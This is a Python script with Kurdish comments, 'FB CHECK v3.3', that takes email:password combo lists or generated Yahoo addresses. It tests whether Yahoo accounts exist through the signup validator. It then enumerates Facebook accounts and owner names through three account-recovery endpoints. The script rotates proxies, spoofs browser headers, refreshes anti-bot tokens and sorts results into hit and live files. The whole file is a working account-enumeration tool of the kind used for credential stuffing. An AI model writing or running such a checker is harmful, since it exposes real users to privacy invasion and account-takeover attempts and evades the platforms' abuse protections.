#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
 ███████╗ ██████╗    ██████╗ ██╗  ██╗ ███████╗  ██████╗ ██╗  ██╗
 ██╔════╝ ██╔══██╗  ██╔════╝ ██║  ██║ ██╔════╝ ██╔════╝ ██║ ██╔╝
 █████╗   ██████╔╝  ██║      ███████║ █████╗   ██║      █████╔╝
 ██╔══╝   ██╔══██╗  ██║      ██╔══██║ ██╔══╝   ██║      ██╔═██╗
 ██║      ██████╔╝  ╚██████╗ ██║  ██║ ███████╗ ╚██████╗ ██║  ██╗
 ╚═╝      ╚═════╝    ╚═════╝ ╚═╝  ╚═╝ ╚══════╝  ╚═════╝ ╚═╝  ╚═╝

 FB CHECK v3.3 — سێشن + lsd + سێ ڕێگا + Blocked Handler
"""
from __future__ import annotations

import argparse
import asyncio
import json
import os
import random
import re
import string
import sys
import time
from urllib.parse import quote

import httpx

VERSION = "3.3"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")

YAHOO_DOMAINS = ["yahoo.com", "ymail.com", "rocketmail.com"]
FIRST = ["james", "emma", "liam", "olivia", "noah", "ava", "ahmed", "ali"]
LAST = ["smith", "jones", "brown", "khan", "ahmed", "hassan", "karim"]

LOGO = [
    "███████╗ ██████╗    ██████╗ ██╗  ██╗ ███████╗  ██████╗ ██╗  ██╗",
    "██╔════╝ ██╔══██╗  ██╔════╝ ██║  ██║ ██╔════╝ ██╔════╝ ██║ ██╔╝",
    "█████╗   ██████╔╝  ██║      ███████║ █████╗   ██║      █████╔╝ ",
    "██╔══╝   ██╔══██╗  ██║      ██╔══██║ ██╔══╝   ██║      ██╔═██╗ ",
    "██║      ██████╔╝  ╚██████╗ ██║  ██║ ███████╗ ╚██████╗ ██║  ██╗",
    "╚═╝      ╚═════╝    ╚═════╝ ╚═╝  ╚═╝ ╚══════╝  ╚═════╝ ╚═╝  ╚═╝",
]

C = {"c": "\033[96m", "m": "\033[95m", "g": "\033[92m",
     "y": "\033[93m", "r": "\033[91m", "d": "\033[90m", "x": "\033[0m"}

STATS = {"checked": 0, "dead": 0, "live": 0, "hit": 0, "error": 0, "blocked": 0, "_last": 0}
LOCK: asyncio.Lock
POOL: list[dict] = []
LSD_RE = re.compile(r'"LSD",\[\],\{"token":"([^"]+)"')

# ─────────── پارسکردن ───────────
NOTFOUND = ("couldn't find", "no results", "didn't match", "no accounts",
            "we couldn't find your account")
JUNK = {"connection_quality", "viewport", "description", "referrer",
        "theme-color", "format-detection", "apple-mobile-web-app-capable"}


def extract_name(t: str) -> str:
    for m in re.finditer(r'"name":"([^"]{1,60})"', t):
        v = m.group(1)
        if v.lower() in JUNK or v.startswith(("twitter:", "og:")):
            continue
        return v
    return ""


def parse_fb(t: str):
    low = t.lower()
    if any(m in low for m in NOTFOUND):
        return "NOTFOUND", ""
    if '"account_id"' in t or 'name="account_id"' in t:
        return "FOUND", extract_name(t)
    nm = extract_name(t)
    if nm:
        return "FOUND", nm
    return "UNKNOWN", ""


def parse_fb_ajax(body: str):
    comp = body.replace(" ", "")
    # ئەگەر فەیسبووک ڕەتیکردەوە (Bot Block)
    if '"error":1357005' in comp or "Your Request Couldn't be Processed" in body:
        return "BLOCKED", ""
    
    if '"status":"OK"' in comp:
        try:
            name = json.loads(body).get("name") or ""
        except Exception:
            name = ""
        return "FOUND", name
    if '"error"' in comp:
        return "NOTFOUND", ""
    return "UNKNOWN", ""


# ─────────── بەشەکانی تر ───────────
def banner(cfg, total):
    pal = [C["c"], C["c"], C["c"], C["m"], C["m"], C["c"]]
    print()
    for line, col in zip(LOGO, pal):
        print(f"  {col}{line}{C['x']}")
    print(f"  {C['d']}──────────────────────────────────────────────────────────{C['x']}")
    print(f"  {C['y']}Yahoo liveness{C['x']} {C['d']}·{C['x']} "
          f"{C['y']}Facebook existence{C['x']}   {C['d']}v{VERSION}{C['x']}")
    mode = "ONLY-FB" if cfg.only_fb else "YAHOO+FB"
    print(f"  {C['d']}mode {C['x']}{C['g']}{mode}{C['x']}"
          f"  {C['d']}·{C['x']} conc {C['g']}{cfg.concurrency}{C['x']}"
          f"  {C['d']}·{C['x']} {C['g']}{total}{C['x']} targets"
          f"  {C['d']}·{C['x']} pool {C['g']}{len(POOL)}{C['x']}")
    print()


def pick() -> dict:
    return random.choice(POOL)


def gen_email() -> str:
    base = random.choice(FIRST)
    if random.random() < 0.5:
        base += random.choice(LAST)
    base += "".join(random.choices(string.digits, k=random.randint(2, 4)))
    return f"{base.lower()}@{random.choice(YAHOO_DOMAINS)}"


def dbg(cfg, tag, r):
    if cfg.debug:
        s = " ".join(r.text.split())[:150]
        sys.stdout.write(f"\r{C['d']}[dbg {tag} {r.status_code}] {s}{C['x']}\n")


def make_client(proxy, cfg):
    return httpx.AsyncClient(
        proxy=proxy, http2=not cfg.http1, trust_env=False,
        follow_redirects=True,
        timeout=httpx.Timeout(cfg.timeout, connect=cfg.timeout),
        limits=httpx.Limits(max_connections=None, max_keepalive_connections=None),
        headers={"User-Agent": UA, "Accept-Language": "en-US,en;q=0.9",
                 "Accept": "text/html,application/json;q=0.9,*/*;q=0.8",
                 "sec-fetch-mode": "navigate", "sec-fetch-site": "same-origin"})


async def warm(entry: dict, cfg) -> bool:
    c = entry["c"]
    for _ in range(2):
        try:
            r = await c.get("https://www.facebook.com/login/identify/?ctx=recover")
            m = LSD_RE.search(r.text)
            if m:
                entry["lsd"] = m.group(1)
                return True
            await asyncio.sleep(1)
        except (httpx.HTTPError, asyncio.TimeoutError) as e:
            if cfg.debug:
                sys.stdout.write(f"\r{C['d']}[dbg warm EXC] {e!r}{C['x']}\n")
            await asyncio.sleep(1)
    return False


# ─────────── فەیسبووک ───────────
async def fb_ajax(email, cfg):
    e = pick()
    if not e["lsd"]:
        # ئەگەر lsd نەبوو، هەوڵ بدە بە خێرایی warm بکەین
        await warm(e, cfg)
        if not e["lsd"]:
            return "UNKNOWN", ""
            
    hdr = {"X-Requested-With": "XMLHttpRequest", "Accept": "*/*",
           "Origin": "https://www.facebook.com",
           "Content-Type": "application/x-www-form-urlencoded",
           "Referer": "https://www.facebook.com/login/identify/?ctx=recover"}
    data = {"email": email, "did": str(random.randint(10**18, 10**19 - 1)),
            "lsd": e["lsd"], "ctx": "recover", "search_type": "email"}
    try:
        r = await e["c"].post(
            "https://www.facebook.com/ajax/login/help/identify.php"
            "?ctx=recover&__a=1&__req=1", data=data, headers=hdr)
        dbg(cfg, "fb1", r)
        body = r.text.replace("for (;;);", "")
        st, name = parse_fb_ajax(body)
        
        # ئەگەر بلۆک کرا، lsdـەکە کۆنە، بیگۆڕە
        if st == "BLOCKED":
            e["lsd"] = None
            return "BLOCKED", ""
            
        return st, name
    except (httpx.HTTPError, asyncio.TimeoutError) as exc:
        if cfg.debug:
            sys.stdout.write(f"\r{C['d']}[dbg fb1 EXC] {exc!r}{C['x']}\n")
    return "UNKNOWN", ""


async def fb_html(email, cfg):
    e = pick()
    hdr = {"Origin": "https://www.facebook.com",
           "Content-Type": "application/x-www-form-urlencoded",
           "Referer": "https://www.facebook.com/login/identify/?ctx=recover"}
    data = {"email": email, "search_type": "email", "_fb_noscript": "1"}
    try:
        r = await e["c"].post(
            "https://www.facebook.com/login/identify/?ctx=recover&ars=facebook_login",
            data=data, headers=hdr)
        dbg(cfg, "fb2", r)
        if r.status_code == 200:
            if "1357005" in r.text:
                return "BLOCKED", ""
            return parse_fb(r.text)
    except (httpx.HTTPError, asyncio.TimeoutError) as exc:
        if cfg.debug:
            sys.stdout.write(f"\r{C['d']}[dbg fb2 EXC] {exc!r}{C['x']}\n")
    return "UNKNOWN", ""


async def fb_mbasic(email, cfg):
    e = pick()
    hdr = {"Origin": "https://mbasic.facebook.com",
           "Content-Type": "application/x-www-form-urlencoded"}
    try:
        r = await e["c"].post(
            "https://mbasic.facebook.com/login/identify/?ctx=recover",
            data={"email": email, "search_type": "email"}, headers=hdr)
        dbg(cfg, "fb3", r)
        if r.status_code == 200:
            if "1357005" in r.text:
                return "BLOCKED", ""
            return parse_fb(r.text)
    except (httpx.HTTPError, asyncio.TimeoutError) as exc:
        if cfg.debug:
            sys.stdout.write(f"\r{C['d']}[dbg fb3 EXC] {exc!r}{C['x']}\n")
    return "UNKNOWN", ""


async def fb_check(email, cfg):
    for fn in (fb_ajax, fb_html, fb_mbasic):
        st, name = await fn(email, cfg)
        if st != "UNKNOWN":
            return st, name
    return "UNKNOWN", ""


# ─────────── یاهوو ───────────
def parse_yahoo(t):
    if "IDENTIFIER_EXISTS" in t or "IDENTIFIER_TAKEN" in t:
        return "EXISTS"
    if "IDENTIFIER_INVALID" in t or '"valid":true' in t.replace(" ", ""):
        return "FREE"
    if "IDENTIFIER_NOT_FOUND" in t:
        return "FREE"
    return "UNKNOWN"


async def yahoo_check(email, cfg):
    e = pick()
    hdr = {"Origin": "https://login.yahoo.com",
           "Referer": "https://login.yahoo.com/account/create"}
    for i in range(cfg.retries + 1):
        try:
            r = await e["c"].post(
                "https://login.yahoo.com/account/module/create?validateField=userId",
                data={"userId": email, "specId": "yidReg", "validateField": "userId"},
                headers=hdr)
            dbg(cfg, "yh", r)
            st = parse_yahoo(r.text)
            if st != "UNKNOWN":
                return st
            return "UNKNOWN"
        except (httpx.HTTPError, asyncio.TimeoutError) as exc:
            if cfg.debug:
                sys.stdout.write(f"\r{C['d']}[dbg yh EXC] {exc!r}{C['x']}\n")
            if i == cfg.retries:
                return "UNKNOWN"
    return "UNKNOWN"


# ─────────── سەرەکی ───────────
async def handle(raw, cfg, out, sem):
    raw = raw.strip()
    if not raw or raw.startswith("#") or "@" not in raw:
        return
    email, _, pw = raw.partition(":") if ":" in raw else (raw, "", "")
    email = email.strip().lower()
    if "@" not in email:
        return
    line = f"{email}:{pw}" if pw else email

    async with sem:
        async with LOCK:
            STATS["checked"] += 1

        y = "SKIP"
        if not cfg.only_fb:
            y = await yahoo_check(email, cfg)
            if y == "FREE":
                async with LOCK:
                    STATS["dead"] += 1
                    out["dead"].write(email + "\n")
                    sys.stdout.write(f"\r{C['d']}[DEAD]{C['x']} {line}\n")
                return

        st, name = await fb_check(email, cfg)

        async with LOCK:
            if st == "FOUND":
                STATS["hit"] += 1
                out["hit"].write(f"{line} | FB:{name}\n")
                sys.stdout.write(f"\r{C['g']}[HIT]{C['x']} {line} "
                                 f"{C['d']}| FB:{name}{C['x']}\n")
            elif st == "NOTFOUND":
                STATS["live"] += 1
                out["live"].write(line + "\n")
                sys.stdout.write(f"\r{C['c']}[LIVE]{C['x']} {line}\n")
            elif st == "BLOCKED":
                STATS["blocked"] += 1
                out["blocked"].write(line + "\n")
                sys.stdout.write(f"\r{C['r']}[BLOCKED]{C['x']} {line}\n")
            else:
                STATS["error"] += 1
                out["unknown"].write(line + "\n")
                sys.stdout.write(f"\r{C['y']}[???]{C['x']} {line} "
                                 f"{C['d']}(yh={y}){C['x']}\n")

        if cfg.delay:
            await asyncio.sleep(random.uniform(*cfg.delay))


async def progress(stop):
    while not stop.is_set():
        await asyncio.sleep(1)
        rate = STATS["checked"] - STATS["_last"]
        STATS["_last"] = STATS["checked"]
        sys.stdout.write(
            f"\r{C['d']}[{STATS['checked']:>5}]{C['x']} {C['g']}{rate}/s{C['x']}"
            f"  hit {C['g']}{STATS['hit']}{C['x']}"
            f"  live {C['c']}{STATS['live']}{C['x']}"
            f"  dead {C['d']}{STATS['dead']}{C['x']}"
            f"  blk {C['r']}{STATS['blocked']}{C['x']}"
            f"  ??? {C['y']}{STATS['error']}{C['x']}   ")
        sys.stdout.flush()


async def run(args):
    global LOCK
    LOCK = asyncio.Lock()

    targets = []
    if args.combo:
        with open(args.combo, encoding="utf-8", errors="ignore") as f:
            targets += [l.strip() for l in f if l.strip()]
    targets += [gen_email() for _ in range(args.generate)]
    if not targets:
        sys.exit("هیچ ئامانجێک نییە — -c یان -g بدە")

    POOL.extend({"c": make_client(p, args), "lsd": None}
                for p in (args.proxies or [None]))

    if not args.no_logo:
        banner(args, len(targets))

    sys.stdout.write(f"{C['d']}[*] warming {len(POOL)} session(s)...{C['x']}\n")
    oks = await asyncio.gather(*(warm(e, args) for e in POOL))
    sys.stdout.write(f"{C['d']}[*] sessions ready: {sum(oks)}/{len(POOL)}{C['x']}\n\n")

    out = {k: open(os.path.join(args.outdir, f"{k}.txt"), "a", encoding="utf-8")
           for k in ("hit", "live", "dead", "unknown", "blocked")}

    sem = asyncio.Semaphore(args.concurrency)
    stop = asyncio.Event()
    prog = asyncio.create_task(progress(stop))
    t0 = time.perf_counter()
    try:
        await asyncio.gather(*(handle(t, args, out, sem) for t in targets))
    finally:
        stop.set()
        await prog
        for e in POOL:
            await e["c"].aclose()
        for f in out.values():
            f.close()

    el = time.perf_counter() - t0
    print(f"\n\n  {C['d']}──────────────────────────────────────────────{C['x']}")
    print(f"  {STATS['checked']} لە {el:.1f}s ({STATS['checked'] / max(el, .001):.0f}/s)")
    print(f"  {C['g']}HIT {STATS['hit']}{C['x']} · {C['c']}LIVE {STATS['live']}{C['x']}"
          f" · DEAD {STATS['dead']} · {C['r']}BLOCKED {STATS['blocked']}{C['x']}"
          f" · {C['y']}??? {STATS['error']}{C['x']}\n")


def main():
    ap = argparse.ArgumentParser(prog="fb_check")
    ap.add_argument("-c", "--combo")
    ap.add_argument("-g", "--generate", type=int, default=0)
    ap.add_argument("--concurrency", type=int, default=20)
    ap.add_argument("-p", "--proxy-file")
    ap.add_argument("--only-fb", action="store_true")
    ap.add_argument("--delay", nargs=2, type=float, metavar=("MIN", "MAX"))
    ap.add_argument("--timeout", type=float, default=20)
    ap.add_argument("--retries", type=int, default=1)
    ap.add_argument("-o", "--outdir", default=".")
    ap.add_argument("--no-logo", action="store_true")
    ap.add_argument("--http1", action="store_true")
    ap.add_argument("--debug", action="store_true")
    args = ap.parse_args()

    if args.proxy_file:
        with open(args.proxy_file, encoding="utf-8") as f:
            args.proxies = [l.strip() for l in f if l.strip()]
    else:
        args.proxies = []

    try:
        asyncio.run(run(args))
    except KeyboardInterrupt:
        print(f"\n{C['y']}[!] وەستێنرا{C['x']}")


if __name__ == "__main__":
    main()